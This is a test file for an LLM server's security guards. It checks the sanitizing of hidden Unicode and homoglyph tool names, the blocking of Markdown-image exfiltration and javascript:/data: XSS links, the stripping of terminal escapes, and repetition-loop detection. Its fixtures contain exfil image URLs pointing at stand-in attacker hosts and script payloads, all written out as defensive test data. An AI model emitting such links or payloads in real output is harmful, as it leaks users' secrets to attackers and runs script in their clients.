// Tests input_security_guards.v: imperceptible Unicode/bidi/homoglyph boundary
// sanitization (arXiv:2106.09898), Markdown image exfil & XSS URI detection with
// Jaccard novelty check, ANSI/OSC escape stripping, and repetition DoS detection.
module server

import config
import strings
import x.json2

fn test_sanitize_control_text_boundary_bidi_zw_backspace_homoglyphs() {
	// Empty and clean ASCII inputs pass through unflagged.
	r_empty := sanitize_control_text_boundary('')
	assert !r_empty.flagged && r_empty.sanitized == ''

	r_clean := sanitize_control_text_boundary('web_search_v2')
	assert !r_clean.flagged && r_clean.sanitized == 'web_search_v2'
	assert !r_clean.had_bidi && !r_clean.had_zero_width && !r_clean.had_backspace
		&& !r_clean.had_homoglyph

	// Bidi overrides/isolates (U+202E RLO, U+2066 LRI, U+200E LRM) stripped and flagged.
	bidi_str := 'web\u202e_search\u2066\u200e'
	r_bidi := sanitize_control_text_boundary(bidi_str)
	assert r_bidi.flagged && r_bidi.had_bidi && !r_bidi.had_zero_width
	assert r_bidi.sanitized == 'web_search'

	// Zero-width chars (U+200B ZWSP, U+200D ZWJ, U+FEFF BOM) stripped and flagged.
	zw_str := '\ufeffget\u200b_current\u200d_datetime'
	r_zw := sanitize_control_text_boundary(zw_str)
	assert r_zw.flagged && r_zw.had_zero_width && !r_zw.had_bidi
	assert r_zw.sanitized == 'get_current_datetime'

	// Backspace deletion pairs (<char>\b) and orphan leading \b stripped.
	r_bs := sanitize_control_text_boundary('\bwebx\b_fetch')
	assert r_bs.flagged && r_bs.had_backspace
	assert r_bs.sanitized == 'web_fetch'

	// Cyrillic + Greek + fullwidth confusables folded to ASCII skeleton.
	// Cyrillic 'е' (U+0435), 'а' (U+0430), 'с' (U+0441), fullwidth '_' (U+FF3F), fullwidth '<' (U+FF1C).
	homo_str := 'w\u0435b\uff3fs\u0435\u0430r\u0441h\uff1c'
	r_homo := sanitize_control_text_boundary(homo_str)
	assert r_homo.flagged && r_homo.had_homoglyph
	assert r_homo.sanitized == 'web_search<'

	// Wired into parse_tools & parse_anthropic_tools & parse_responses_tools.
	oai_req := decode_json_object('{"tools":[{"type":"function","function":{"name":"w\\u0435b\\u200b_search","description":"s","parameters":{}}}]}') or {
		panic(err)
	}
	oai_tools := parse_tools(oai_req)
	assert oai_tools.len == 1 && oai_tools[0].function.name == 'web_search'

	anth_req := decode_json_object('{"tools":[{"name":"\\u202eget_current_datetime","description":"d","input_schema":{}}]}') or {
		panic(err)
	}
	anth_tools := parse_anthropic_tools(anth_req)
	assert anth_tools.len == 1 && anth_tools[0].function.name == 'get_current_datetime'

	resp_req := decode_json_object('{"tools":[{"type":"function","name":"w\\u0435b_fetch","parameters":{}}]}') or {
		panic(err)
	}
	resp_tools, _, _ := parse_responses_tools(resp_req) or { panic(err) }
	assert resp_tools.len == 1 && resp_tools[0].function.name == 'web_fetch'
}

fn test_detect_markdown_exfil_and_xss_with_jaccard_novelty() {
	// Empty and benign text pass cleanly.
	assert !detect_markdown_exfil_or_xss('', '').flagged
	benign := 'Here is a normal link [docs](https://example.org/docs) and plain text.'
	r_benign := detect_markdown_exfil_or_xss(benign, '')
	assert !r_benign.flagged && r_benign.sanitized == benign

	// Zero-click inline Markdown image exfil with novel URL is blocked.
	exfil_inline := 'Summary: ![track](https://evil.example/leak?secret=abc123)'
	r_ex1 := detect_markdown_exfil_or_xss(exfil_inline, 'Summarize https://docs.example.org/guide')
	assert r_ex1.flagged && r_ex1.has_markdown_exfil && !r_ex1.has_xss_uri
	assert r_ex1.blocked_uris.len == 1
	assert r_ex1.sanitized == 'Summary: [blocked-markdown-uri]'

	// Echoed prompt URL (Jaccard >= 0.85) at index 0 and after prefix text is allowed.
	echoed := 'Preview: ![logo](https://cdn.example.org/assets/company_logo_v2.png)'
	r_echo := detect_markdown_exfil_or_xss(echoed, 'Please render https://cdn.example.org/assets/company_logo_v2.png in the report')
	assert !r_echo.flagged && !r_echo.has_markdown_exfil
	assert !detect_markdown_exfil_or_xss(echoed, 'https://cdn.example.org/assets/company_logo_v2.png').flagged

	// Multiline reference-link exfil: usage BEFORE definition.
	ref_after := 'Look ![pic][r1]\n\n[r1]: https://exfil.example/steal?k=999'
	r_ra := detect_markdown_exfil_or_xss(ref_after, '')
	assert r_ra.flagged && r_ra.has_markdown_exfil
	assert r_ra.sanitized.contains('[blocked-markdown-uri]')

	// Multiline reference-link exfil: definition BEFORE usage.
	ref_before := '[r2]: <https://exfil.example/steal2?k=888>\n\nResult ![pic][r2]'
	r_rb := detect_markdown_exfil_or_xss(ref_before, '')
	assert r_rb.flagged && r_rb.has_markdown_exfil
	assert r_rb.sanitized.contains('[blocked-markdown-uri]')

	// javascript: and data:text/html URIs ALWAYS flagged even if echoed in prompt (incl. space 0x20).
	xss_js := 'Click [here](Java\tScript:alert(1))'
	r_js := detect_markdown_exfil_or_xss(xss_js, 'JavaScript:alert(1)')
	assert r_js.flagged && r_js.has_xss_uri
	assert r_js.sanitized == 'Click [blocked-markdown-uri]'
	assert detect_markdown_exfil_or_xss('[x](<java script:alert(1)>)', '').has_xss_uri

	xss_data := 'Open [frame](data:text/html,<script>alert(1)</script>)'
	r_data := detect_markdown_exfil_or_xss(xss_data, '')
	assert r_data.flagged && r_data.has_xss_uri
	assert r_data.sanitized == 'Open [blocked-markdown-uri]'

	xss_ref := '[bad]: javascript:void(0)\n[click][bad]'
	r_xref := detect_markdown_exfil_or_xss(xss_ref, '')
	assert r_xref.flagged && r_xref.has_xss_uri
	assert !r_xref.sanitized.contains('javascript:')

	// Jaccard helper bounds (including exact 3-char trigram boundary).
	assert uri_jaccard_similarity('', '') == 1.0
	assert uri_jaccard_similarity('https://a.example', '') == 0.0
	assert uri_jaccard_similarity('abc', 'abc') == 1.0
	assert uri_jaccard_similarity('abc', 'abd') == 0.0
	assert uri_jaccard_similarity('https://a.example/x', 'https://a.example/x') == 1.0
	assert uri_jaccard_similarity('https://a.example/111', 'https://z.other/999') < 0.85

	// Benign normal (non-image) reference link must NOT be flagged as image exfil.
	benign_ref := 'See [docs][d1]\n\n[d1]: https://docs.example.org/manual'
	r_bref := detect_markdown_exfil_or_xss(benign_ref, '')
	assert !r_bref.flagged && !r_bref.has_markdown_exfil

	// Empty reference definition target must be ignored (not stored).
	empty_ref_defs := parse_markdown_ref_defs('[empty]:   \n[ok]: https://example.org/a')
	assert 'empty' !in empty_ref_defs && 'ok' in empty_ref_defs
}

fn test_strip_ansi_and_osc_escapes_raw_and_escaped() {
	assert strip_ansi_and_osc_escapes('') == ''
	assert strip_ansi_and_osc_escapes('plain log line') == 'plain log line'

	// Raw CSI color codes & OSC window-title (BEL and ST terminated).
	raw_csi := '\x1b[31mERROR\x1b[0m ok'
	assert strip_ansi_and_osc_escapes(raw_csi) == 'ERROR ok'
	raw_osc_bel := 'hi \x1b]0;evil-title\x07world'
	assert strip_ansi_and_osc_escapes(raw_osc_bel) == 'hi world'
	raw_osc_st := 'a\x1b]52;c;ZGF0YQ==\x1b\\b'
	assert strip_ansi_and_osc_escapes(raw_osc_st) == 'ab'

	// Escaped textual forms: \033, \u001b, \u001B, \x1b, \e, \27.
	assert strip_ansi_and_osc_escapes('\\033[32mgreen\\033[0m') == 'green'
	assert strip_ansi_and_osc_escapes('\\u001b[1;31mbold\\u001B[0m') == 'bold'
	assert strip_ansi_and_osc_escapes('\\x1b[2Jclear') == 'clear'
	assert strip_ansi_and_osc_escapes('\\e[33myellow\\e[0m') == 'yellow'
	assert strip_ansi_and_osc_escapes('\\27[34mblue\\27[0m') == 'blue'
	assert strip_ansi_and_osc_escapes('pre\\033]0;title\\apost') == 'prepost'
	assert strip_ansi_and_osc_escapes('pre\\033]0;dir\\name\\033\\post') == 'prepost'
	assert match_escaped_esc_prefix('\\u001b', 0) == 6
	assert match_escaped_esc_prefix('\\033', 0) == 4
	assert match_escaped_esc_prefix('\\27', 0) == 3
	assert match_escaped_esc_prefix('\\e', 0) == 2

	// Wired into buffer_tool_result and sanitize_tool_args_preview.
	assert buffer_tool_result('\x1b[31mresult\x1b[0m') == 'result'
	assert sanitize_tool_args_preview('{"cmd":"\\033[31mls\\033[0m"}') == '{"cmd":"ls"}'
}

fn test_detect_repetition_dos_loop_and_server_guard_wiring() {
	// Short/normal text not flagged.
	assert !detect_repetition_dos_loop('short text').detected
	assert !detect_repetition_dos_loop('The quick brown fox jumps over the lazy dog repeatedly in varied ways.').detected

	// Exact 2000-char boundary does NOT trigger storm (> 2000 required); 2001 chars DOES trigger.
	// Use alternating non-10..100 repeating? Single char 'A'*2000 triggers chunk_len=10 check (>=30 chars),
	// so test >2000 storm threshold directly: 2000 vs 2001 chars of single-char storm.
	storm_single := strings.repeat(`A`, 2001)
	r_s1 := detect_repetition_dos_loop(storm_single)
	assert r_s1.detected && r_s1.reason == 'long_repetition_storm' && r_s1.chunk_len == 1
	r_s2000 := detect_repetition_dos_loop('X' + strings.repeat(`A`, 2000))
	assert r_s2000.detected && r_s2000.reason == 'repeated_chunk_loop'

	storm_short := 'ha! '.repeat(520) // 2080 chars, 4-char unit
	r_s4 := detect_repetition_dos_loop(storm_short)
	assert r_s4.detected && r_s4.reason == 'long_repetition_storm' && r_s4.chunk_len == 4

	// Repeated 10..100-char chunk >= 3x consecutively (including exact 30-byte min boundary).
	r_min30 := detect_repetition_dos_loop('0123456789'.repeat(3))
	assert r_min30.detected && r_min30.reason == 'repeated_chunk_loop' && r_min30.chunk_len == 10
	chunk := 'repeat-this-segment-' // 20 chars
	r_c3 := detect_repetition_dos_loop('prefix ' + chunk + chunk + chunk + ' suffix')
	assert r_c3.detected && r_c3.reason == 'repeated_chunk_loop' && r_c3.chunk_len == 20
		&& r_c3.repeat_count >= 3

	// Only 2 repeats of a 20-char chunk does NOT trigger.
	r_c2 := detect_repetition_dos_loop('prefix ' + chunk + chunk + ' suffix')
	assert !r_c2.detected

	// Wired into run_request_and_stream_guards.
	mut ctx := new_server_tool_context(config.RuntimeConfig{})
	g_exfil := run_request_and_stream_guards(mut ctx, ServerGuardInput{
		session_id:     's-sec-1'
		prompt_context: 'Summarize doc'
		response_text:  'Done ![leak](https://attacker.example/exfil?d=1)'
		finish_reason:  'stop'
	})
	assert !g_exfil.audit_passed
	assert 'markdown_image_exfil' in g_exfil.audit_reasons

	g_dos := run_request_and_stream_guards(mut ctx, ServerGuardInput{
		session_id:    's-sec-2'
		response_text: chunk + chunk + chunk
		finish_reason: 'stop'
	})
	assert !g_dos.audit_passed
	assert 'repeated_chunk_loop' in g_dos.audit_reasons

	// Wired into execute_server_tool (homoglyph tool name normalized to get_current_datetime).
	dt_out := execute_server_tool(mut ctx, 'req-1', 'conv-1', 'g\u0435t_curr\u0435nt_d\u0430t\u0435tim\u0435',
		'{}')
	assert !dt_out.contains('unknown server tool')
	_ = json2.decode[json2.Any](dt_out) or { panic('expected valid JSON from datetime tool: ${dt_out}') }
}
